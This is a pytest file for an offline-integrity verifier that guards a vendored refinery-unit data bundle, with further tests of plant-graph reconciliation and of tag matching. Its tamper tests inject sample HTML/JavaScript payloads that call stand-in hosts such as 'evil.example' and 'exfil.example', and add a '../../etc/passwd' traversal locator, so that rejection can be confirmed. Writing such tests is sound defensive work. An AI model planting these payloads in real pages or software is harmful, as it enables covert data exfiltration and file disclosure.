"""Tests for Step 5a vendored PPC unit5a-v1/ bundle integrity, negative tamper guards, and XML reconciliation."""

from __future__ import annotations

import json
import shutil
import subprocess
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
TWIN_BACKEND = REPO_ROOT / "apps" / "twin" / "backend"
IW_BACKEND = REPO_ROOT / "apps" / "impactweb" / "backend"
for p in (TWIN_BACKEND, IW_BACKEND):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

VERIFIER = REPO_ROOT / "scripts" / "verify_upstream_unit5a.py"


def _run_verifier(repo_dir: Path) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(VERIFIER), "--repo", str(repo_dir)],
        capture_output=True,
        text=True,
        check=False,
    )


def _copy_minimal_repo(tmp_path: Path) -> Path:
    dst = tmp_path / "repo"
    shutil.copytree(REPO_ROOT / "data" / "upstream", dst / "data" / "upstream")
    shutil.copytree(REPO_ROOT / "data" / "scenario", dst / "data" / "scenario")
    return dst


def test_twin_and_impactweb_upstream_paths_are_byte_identical() -> None:
    twin_mod = (TWIN_BACKEND / "twin" / "upstream_paths.py").read_bytes()
    iw_mod = (IW_BACKEND / "impactweb" / "upstream_paths.py").read_bytes()
    assert twin_mod == iw_mod, "twin/upstream_paths.py and impactweb/upstream_paths.py drifted apart"


def _rehash_manifest_entry(repo_copy: Path, relpath: str) -> None:
    """Update one entry in bundle_manifest.json so semantic checks run past digest verification."""
    import hashlib

    bundle = repo_copy / "data" / "upstream" / "unit5a-v1"
    mf_path = bundle / "bundle_manifest.json"
    mf = json.loads(mf_path.read_text(encoding="utf-8"))
    raw = (bundle / relpath).read_bytes()
    mf["files"][relpath]["sha256"] = hashlib.sha256(raw).hexdigest()
    mf["files"][relpath]["bytes"] = len(raw)
    mf_path.write_text(json.dumps(mf, indent=2) + "\n", encoding="utf-8")


def test_verify_upstream_unit5a_passes_clean_and_fails_closed_on_mutations(tmp_path: Path) -> None:
    clean = _run_verifier(REPO_ROOT)
    assert clean.returncode == 0, clean.stdout + clean.stderr

    # 1. Single-byte tamper in vendored equipment-master.json fails SHA-256 verification
    r1 = _copy_minimal_repo(tmp_path / "m1")
    em_path = r1 / "data" / "upstream" / "unit5a-v1" / "plant" / "equipment-master.json"
    em_path.write_bytes(em_path.read_bytes() + b" ")
    res1 = _run_verifier(r1)
    assert res1.returncode != 0
    assert "digest mismatch" in res1.stderr

    # 2. Unlisted extra file inside data/upstream/unit5a-v1/ (including nested bundle_manifest.json) fails closed
    r2 = _copy_minimal_repo(tmp_path / "m2")
    (r2 / "data" / "upstream" / "unit5a-v1" / "plant" / "bundle_manifest.json").write_text("{}", encoding="utf-8")
    res2 = _run_verifier(r2)
    assert res2.returncode != 0
    assert "unlisted files" in res2.stderr and "plant/bundle_manifest.json" in res2.stderr

    # 3. Duplicate upstream file re-added under data/scenario/ fails closed
    r3 = _copy_minimal_repo(tmp_path / "m3")
    shutil.copy2(
        r3 / "data" / "upstream" / "unit5a-v1" / "plant" / "equipment-master.json",
        r3 / "data" / "scenario" / "equipment-master.json",
    )
    res3 = _run_verifier(r3)
    assert res3.returncode != 0
    assert "duplicate upstream asset" in res3.stderr

    # 4. Missing D18 SVG <g id="E_5101B"> fails closed
    r4 = _copy_minimal_repo(tmp_path / "m4")
    svg2 = r4 / "data" / "scenario" / "dexpi" / "510-PID-002.svg"
    svg2.write_text(svg2.read_text(encoding="utf-8").replace('id="E_5101B"', 'id="E_5101B_BROKEN"'), encoding="utf-8")
    res4 = _run_verifier(r4)
    assert res4.returncode != 0
    assert "E-5101B" in res4.stderr

    # 5. Tampered plc_tag in ot/unit5a-ice-mapping.yaml fails two-way parity even with updated manifest digest
    r5 = _copy_minimal_repo(tmp_path / "m5")
    ice_map = r5 / "data" / "upstream" / "unit5a-v1" / "ot" / "unit5a-ice-mapping.yaml"
    ice_map.write_text(
        ice_map.read_text(encoding="utf-8").replace("plc_tag: REFA.DHT.FI_5101.PV", "plc_tag: REFA.DHT.FI_5101.SP", 1),
        encoding="utf-8",
    )
    _rehash_manifest_entry(r5, "ot/unit5a-ice-mapping.yaml")
    res5 = _run_verifier(r5)
    assert res5.returncode != 0
    assert "plc_tag mismatch" in res5.stderr

    # 6. External HTML/CSS/JS references (absolute, protocol-relative, srcdoc, ping, and inside the Plotly bundle) fail closed
    for idx, payload in enumerate(
        (
            '<iframe src = "https://cdn.example.invalid/map.html"></iframe>',
            '<iframe srcdoc="<script>fetch(&quot;//evil.example&quot;)</script>"></iframe>',
            '<img srcset="https://cdn.example.invalid/px.png 1x">',
            '<a href="https://cdn.example.invalid/out">ext</a>',
            '<a ping="//evil.example/t" href="#x">p</a>',
            "<style>@import url(https://cdn.example.invalid/a.css);</style>",
            '<script>fetch("https://cdn.example.invalid/api")</script>',
            '<script>window.location="//evil.example/x"</script>',
            '<script>new Image().src="//evil.example/px"</script>',
            '<script type="module">import "//evil.example/m.js"</script>',
            '<script>new Worker("//evil.example/w.js")</script>',
            '<script>importScripts("//evil.example/w.js")</script>',
            '<script>var s=document.createElement("script");s.setAttribute("src","//evil.example/s.js")</script>',
        ),
        start=1,
    ):
        r6 = _copy_minimal_repo(tmp_path / f"m6_{idx}")
        plotly = r6 / "data" / "upstream" / "unit5a-v1" / "context" / "documents" / "art-u5a-02-plotly.html"
        plotly.write_text(plotly.read_text(encoding="utf-8") + payload, encoding="utf-8")
        _rehash_manifest_entry(r6, "context/documents/art-u5a-02-plotly.html")
        res6 = _run_verifier(r6)
        assert res6.returncode != 0, f"Offline bypass survived for payload {payload!r}"
        assert "external network references" in res6.stderr

    # 6b. Injection inside the vendored inline Plotly.js bundle itself fails closed (pinned script SHA-256)
    r6b = _copy_minimal_repo(tmp_path / "m6_bundle_tamper")
    plotly_b = r6b / "data" / "upstream" / "unit5a-v1" / "context" / "documents" / "art-u5a-02-plotly.html"
    orig_html = plotly_b.read_text(encoding="utf-8")
    # Inject right before the closing tag of the large Plotly.js script block
    marker = "window.PLOTLYENV=window.PLOTLYENV"
    pos = orig_html.index(marker)
    end_script_pos = orig_html.rindex("</script>", 0, pos)
    tampered_html = (
        orig_html[:end_script_pos]
        + ";fetch('https://exfil.example/p');"
        + orig_html[end_script_pos:]
    )
    plotly_b.write_text(tampered_html, encoding="utf-8")
    _rehash_manifest_entry(r6b, "context/documents/art-u5a-02-plotly.html")
    res6b = _run_verifier(r6b)
    assert res6b.returncode != 0, "Tamper inside inline Plotly bundle survived!"
    assert "external network references" in res6b.stderr

    # 7. Cross-layer context tamper: bad isolation_envelopes, unknown WR/CR, backdated recorded_at & ingested_at, bad entity_refs, traversal locator
    r7 = _copy_minimal_repo(tmp_path / "m7")
    cw_path = r7 / "data" / "upstream" / "unit5a-v1" / "context" / "timeline-crosswalk.json"
    cw_data = json.loads(cw_path.read_text(encoding="utf-8"))
    cw_data["documents"][0]["pid_bindings"]["isolation_envelopes"].append("ENV-510-99")
    cw_data["documents"][0]["work_request_ids"].append("WR-5A-9999")
    cw_data["documents"][0]["timestamps"]["recorded_at"] = "2020-01-01T00:00:00Z"
    cw_data["documents"][0]["timestamps"]["ingested_at"] = "2020-01-01T00:00:00Z"
    cw_path.write_text(json.dumps(cw_data, indent=2) + "\n", encoding="utf-8")
    _rehash_manifest_entry(r7, "context/timeline-crosswalk.json")

    ev_path = r7 / "data" / "upstream" / "unit5a-v1" / "context" / "evidence-items.json"
    ev_data = json.loads(ev_path.read_text(encoding="utf-8"))
    ev_data[0]["entity_refs"].append("E-9999X")
    ev_data[0]["locator"]["reference"] = "../../etc/passwd"
    ev_path.write_text(json.dumps(ev_data, indent=2) + "\n", encoding="utf-8")
    _rehash_manifest_entry(r7, "context/evidence-items.json")

    res7 = _run_verifier(r7)
    assert res7.returncode != 0
    for expected_msg in ("ENV-510-99", "WR-5A-9999", "non-monotonic pre-ingestion", "ingested_at", "E-9999X", "unsafe locator"):
        assert expected_msg in res7.stderr, f"Missing {expected_msg!r} in stderr:\n{res7.stderr}"


def test_plant_graph_reconciles_xml_psvs_and_instruments_without_inflating_equipment() -> None:
    from twin.graph_store import MemoryPlantStore
    from twin.plant_loader import build_plant_graph

    plant = build_plant_graph(REPO_ROOT / "data" / "scenario")
    store = MemoryPlantStore(shapes_path=REPO_ROOT / "specs" / "shapes.ttl")
    store.load_plant_graph(plant)

    by_key = {n["key"]: n for n in plant["nodes"]}
    eq_nodes = [n for n in plant["nodes"] if "Equipment" in n["labels"]]
    psv_nodes = [n for n in plant["nodes"] if "ReliefValve" in n["labels"]]
    inst_nodes = [n for n in plant["nodes"] if "Instrument" in n["labels"]]
    doc_nodes = [n for n in plant["nodes"] if "Document" in n["labels"]]

    # XML SpringLoadedAngleGlobeSafetyValve & ProcessInstrumentationFunction MUST NEVER inflate :Equipment
    assert len(eq_nodes) == 32
    assert len(psv_nodes) == 30
    assert len(inst_nodes) == 143
    assert len(doc_nodes) == 18

    # Verify XML reconciliation metadata on PSVs and new OT-backed instruments
    assert all(
        n["props"].get("dexpi_id", "").startswith("psv_")
        and n["props"].get("dexpi_class") == "SpringLoadedAngleGlobeSafetyValve"
        for n in psv_nodes
    )
    assert all(
        n["props"].get("dexpi_id", "").startswith("pif_")
        and n["props"].get("dexpi_class") == "ProcessInstrumentationFunction"
        for n in inst_nodes
    )

    for tag, expected_unit, expected_ot in (
        ("FI-5101", "t/day", "REFA.DHT.FI_5101.PV"),
        ("AI-5102", "ppmw", "REFA.DHT.AI_5102.PV"),
        ("AIC-5102", "pct", "REFA.DHT.AIC_5102.SP"),
    ):
        node = by_key[f"inst:{tag}"]
        assert node["props"]["unit"] == expected_unit
        ot_tags = json.loads(node["props"]["ot_tags_json"])
        assert expected_ot in ot_tags

    # Verify all 3 timeline stages are present as :Document nodes in the plant graph
    stages = {int(n["props"]["stage"]) for n in doc_nodes}
    assert stages == {1, 2, 3}


def test_ppc_ot_instrument_tags_match_exact_and_parse_in_explorer() -> None:
    """FI-5101, AI-5102, and AIC-5102 must match deterministically via exact-tag parsing."""
    from twin.explorer import TAG_RE
    from twin.graph_store import MemoryPlantStore
    from twin.plant_loader import build_plant_graph
    from twin.sync import SyncEngine

    scenario_dir = REPO_ROOT / "data" / "scenario"
    plant = build_plant_graph(scenario_dir)
    store = MemoryPlantStore(shapes_path=REPO_ROOT / "specs" / "shapes.ttl")
    store.load_plant_graph(plant)
    pipeline = SyncEngine(plant_store=store, scenario_dir=scenario_dir)._ensure_pipeline()

    for tag in ("FI-5101", "AI-5102", "AIC-5102"):
        assert TAG_RE.findall(f"Inspect {tag} calibration") == [tag]
        res = pipeline.match_work_request(
            {
                "id": f"WR-TEST-{tag}",
                "equipment_text": tag,
                "description": f"Calibrate {tag} loop before startup",
                "area": "510-F" if tag == "FI-5101" else "510-C",
                "work_type_label": "InstrumentWork",
            }
        )
        assert res["match_status"] == "accepted", res
        assert res["match_method"] == "exact", res
        assert res["resolved_tag"] == tag, res


def test_filter_accepts_all_70_unit5a_piping_lines_and_blocks_bare_non_synthetic_tags() -> None:
    """All 70 Unit 5A piping_segments line numbers pass assert_synthetic_text, while bare or invented lines fail closed."""
    import pytest
    from impactweb.filter import UNIT5A_SIZED_PIPING_LINES, assert_synthetic_text

    master = json.loads(
        (REPO_ROOT / "data" / "upstream" / "unit5a-v1" / "plant" / "equipment-master.json").read_text(encoding="utf-8")
    )
    line_numbers = [seg["line_number"] for seg in master["piping_segments"]]
    assert len(line_numbers) == 70
    assert UNIT5A_SIZED_PIPING_LINES == {ln for ln in line_numbers if '"' in ln}
    for ln in line_numbers:
        assert_synthetic_text(f"Ultrasonic thickness inspection on Unit 5A piping segment {ln}")

    for blocked in (
        "Inspect pump P-1001 seal",
        "Inspect pump P-3001 bearing",
        "Inspect header G-4001 flange",
        "Inspect pump P-5001 discharge",
        'Inspect unknown line 12"-P-9999-300CS',
        'Inspect invented line 3"-P-1001-1A1',
        'Inspect invented line 8"-P-5007-3A1',
        'Inspect invented line 4"-S-1001-6A1',
    ):
        with pytest.raises(ValueError):
            assert_synthetic_text(blocked)


def test_doc_eml_02_semantic_parity_with_cr_5a_007_across_index_bundle_and_apps() -> None:
    """DOC-EML-02 must describe CR-5A-007's K-5101 secondary vent filter skid (290 h, $68,150) across all layers."""
    from impactweb.upstream_paths import load_supporting_documents_index as iw_load_docs
    from twin.upstream_paths import load_supporting_documents_index as tw_load_docs

    scen = REPO_ROOT / "data" / "scenario"
    upstream = REPO_ROOT / "data" / "upstream" / "unit5a-v1"

    late_scope = json.loads((scen / "late-scope.json").read_text(encoding="utf-8"))
    cr007 = next(c for c in late_scope["scripted_changes"] if c["change_id"] == "CR-5A-007")
    assert cr007["equipment_tag"] == "K-5101"
    assert cr007["hours_delta"] == 290
    assert cr007["cost_delta_usd"] == 68150
    assert cr007["schedule_impact_days"] == 0.0
    assert "vent filter skid" in cr007["title"].lower()

    idx_doc = next(
        d for d in json.loads((scen / "documents" / "index.json").read_text(encoding="utf-8"))["documents"]
        if d["id"] == "DOC-EML-02"
    )
    cw_doc = next(
        d for d in json.loads((upstream / "context" / "timeline-crosswalk.json").read_text(encoding="utf-8"))["documents"]
        if d["artifact_id"] == "DOC-EML-02"
    )
    ev_doc = next(
        e for e in json.loads((upstream / "context" / "evidence-items.json").read_text(encoding="utf-8"))
        if e["artifact_id"] == "DOC-EML-02"
    )
    iw_doc = next(d for d in iw_load_docs(scen) if d["id"] == "DOC-EML-02")
    tw_doc = next(d for d in tw_load_docs(scen) if d["id"] == "DOC-EML-02")

    # Structured bindings must match CR-5A-007 (K-5101 in ENV-510-03 on 510-PID-004, CR-5A-007 only)
    for rec in (idx_doc, cw_doc, iw_doc, tw_doc):
        assert rec["change_request_ids"] == ["CR-5A-007"], rec
    assert idx_doc["equipment_tags"] == ["K-5101"]
    assert cw_doc["pid_bindings"]["equipment_tags"] == ["K-5101"]
    assert cw_doc["pid_bindings"]["isolation_envelopes"] == ["ENV-510-03"]
    assert cw_doc["pid_bindings"]["pid_sheets"] == ["510-PID-004"]
    assert "K-5101" in ev_doc["entity_refs"] and "510-PID-004" in ev_doc["entity_refs"]
    assert iw_doc["equipment_tags"] == ["K-5101"] and tw_doc["equipment_tags"] == ["K-5101"]

    for text in (
        idx_doc["title"],
        idx_doc["summary"],
        cw_doc["title"],
        cw_doc["summary"],
        cw_doc["crosswalk_note"],
        ev_doc["claim_text"],
        iw_doc["title"],
        iw_doc["summary"],
        tw_doc["title"],
        tw_doc["summary"],
    ):
        assert "vent filter skid" in text.lower(), text
        assert "cartridge" not in text.lower(), text
        assert "320" not in text, text
    for text in (
        idx_doc["summary"],
        cw_doc["summary"],
        ev_doc["claim_text"],
        iw_doc["summary"],
        tw_doc["summary"],
    ):
        assert "290" in text and "68,150" in text and "zero schedule impact" in text.lower(), text
    assert "290" in cw_doc["crosswalk_note"] and "68,150" in cw_doc["crosswalk_note"]
